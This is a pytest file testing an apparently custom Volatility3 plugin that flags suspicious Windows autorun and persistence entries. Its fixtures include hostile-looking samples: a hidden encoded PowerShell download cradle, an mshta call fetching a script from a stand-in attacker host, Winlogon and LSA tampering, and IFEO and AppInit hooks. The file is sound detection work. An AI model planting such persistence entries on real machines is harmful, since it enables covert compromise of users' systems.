"""Unit tests for the pure-Python triage heuristics (no memory image needed).

Run:  python -m pytest tests/ -q     (volatility3 must be importable)
"""
import importlib.util
import pathlib

spec = importlib.util.spec_from_file_location(
    "autoruns", pathlib.Path(__file__).resolve().parents[1] / "plugins" / "autoruns.py")
ar = importlib.util.module_from_spec(spec)
spec.loader.exec_module(ar)


def f(cat, name, data, extra=""):
    return ar.assess(cat, name, data, extra)


def test_benign_run_entry():
    assert f("Run", "ctfmon", r"C:\WINDOWS\system32\ctfmon.exe") == []
    assert ar.score([]) == "INFO"


def test_temp_path_and_script():
    assert "TEMP_PATH" in f("Run", "x", r"C:\Documents and Settings\u\Local Settings\Temp\a.exe")
    fl = f("Run", "x", r"wscript.exe C:\Users\Public\a.vbs")
    assert "TEMP_PATH+SCRIPT" in fl and ar.score(fl) == "HIGH"


def test_encoded_powershell_and_url():
    fl = f("Run", "u", "powershell -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAKQ==")
    assert "ENCODED" in fl and ar.score(fl) == "HIGH"
    assert "URL" in f("RunOnce", "u", "mshta http://evil.example/a.hta")


def test_winlogon_tamper():
    assert f("Winlogon", "Shell", "explorer.exe") == []
    assert f("Winlogon", "Shell", "explorer.exe, evil.exe") == ["WINLOGON_TAMPER"]
    assert f("Winlogon", "Userinit", r"C:\WINDOWS\system32\userinit.exe,") == []
    assert "WINLOGON_TAMPER" in f("Winlogon", "Userinit", r"C:\WINDOWS\system32\userinit.exe,C:\x\bad.exe")


def test_appinit_ifeo_silentexit():
    assert "APPINIT" in f("AppInit_DLLs", "AppInit_DLLs", r"C:\x\hook.dll")
    assert f("AppInit_DLLs", "AppInit_DLLs", "") == []
    assert "IFEO_DEBUGGER" in f("IFEO-Debugger", "Debugger", r"C:\Windows\System32\cmd.exe")
    assert f("IFEO-Debugger", "Debugger", "vsjitdebugger.exe") == []
    assert "SILENTEXIT" in f("SilentProcessExit", "MonitorProcess", "c:\\x.exe")


def test_lsa_and_bootexecute():
    assert f("LSA", "Authentication Packages", "msv1_0") == []
    assert "LSA_UNKNOWN" in f("LSA", "Authentication Packages", "msv1_0\nmimilib")
    assert f("BootExecute", "BootExecute", "autocheck autochk *") == []
    assert "BOOTEXEC_TAMPER" in f("BootExecute", "BootExecute", "autocheck autochk *\nevil")


def test_masquerade_and_double_ext():
    assert "MASQUERADE" in f("Run", "x", r"C:\Users\a\svchost.exe")
    assert f("Run", "x", r"C:\WINDOWS\system32\svchost.exe -k netsvcs") == []
    assert "DOUBLE_EXT" in f("Run", "x", r"C:\data\invoice.pdf.exe")


def test_unquoted_service_path():
    assert "UNQUOTED_PATH" in f("Service", "svc", r"C:\Program Files\Some App\svc.exe -x")
    assert f("Service", "svc", r'"C:\Program Files\Some App\svc.exe" -x') == []


def test_exe_hijack():
    assert f("ExeHijack", "(Default)", '"%1" %*') == []
    assert "EXE_HIJACK" in f("ExeHijack", "(Default)", r"C:\x\wrap.exe ""%1"" %*")


def test_first_executable():
    assert ar.first_executable('"C:\\a b\\c.exe" -x') == "C:\\a b\\c.exe"
    assert ar.first_executable(r"C:\x\y.exe /s") == r"C:\x\y.exe"


# ---- regression tests from the Windows 11 24H2 x64 image (13Cubed challenge) ----
def test_win11_default_vmapplet_not_flagged():
    # Windows 10/11 default value; was a false HIGH before v1.1
    assert f("Winlogon", "VMApplet", "SystemPropertiesPerformance.exe /pagefile") == []
    assert f("Winlogon", "VMApplet", r"C:\Windows\System32\SystemPropertiesPerformance.exe /pagefile") == []
    assert "WINLOGON_TAMPER" in f("Winlogon", "VMApplet", r"C:\Users\Public\SystemPropertiesPerformance.exe /pagefile")
    assert "WINLOGON_TAMPER" in f("Winlogon", "VMApplet", "evil.exe")


def test_win11_onedrive_run_key_is_info_but_lookalike_is_flagged():
    ok = r'"C:\Users\Robert Paulson\AppData\Local\Microsoft\OneDrive\OneDrive.exe" /background'
    assert f("Run", "OneDrive", ok) == []
    bad = r'"C:\Users\Robert Paulson\AppData\Local\Microsoft\OneDrive\x\OneDrive.exe" /background'
    assert "TEMP_PATH" in f("Run", "OneDrive", bad)
    assert "TEMP_PATH" in f("Run", "OneDrive", r"C:\Users\a\AppData\Roaming\OneDrive.exe")
    assert "TEMP_PATH+SCRIPT" in f("Run", "OneDrive", r"C:\Users\a\AppData\Local\Microsoft\OneDrive\OneDrive.exe.bat")


def test_win11_default_entries_are_info():
    assert ar.score(f("Run", "SecurityHealth", r"%windir%\system32\SecurityHealthSystray.exe")) == "INFO"
    assert ar.score(f("Run", "VMware User Process",
                      r'"C:\Program Files\VMware\VMware Tools\vmtoolsd.exe" -n vmusr')) == "INFO"
    assert f("Winlogon", "Userinit", "C:\\WINDOWS\\system32\\userinit.exe,") == []
    assert f("NetshHelper", "rpc", "rpcnsh.dll") == []
    svc = f("Service", "BITS", r"%SystemRoot%\System32\svchost.exe -k netsvcs -p  [ServiceDll=%SystemRoot%\System32\qmgr.dll]",
            r"Start=2 ServiceDll=%SystemRoot%\System32\qmgr.dll")
    assert svc == []


def test_appcertdlls_is_high():
    assert ar.score(f("AppCertDLLs", "x", r"C:\Windows\System32\evil.dll")) == "HIGH"
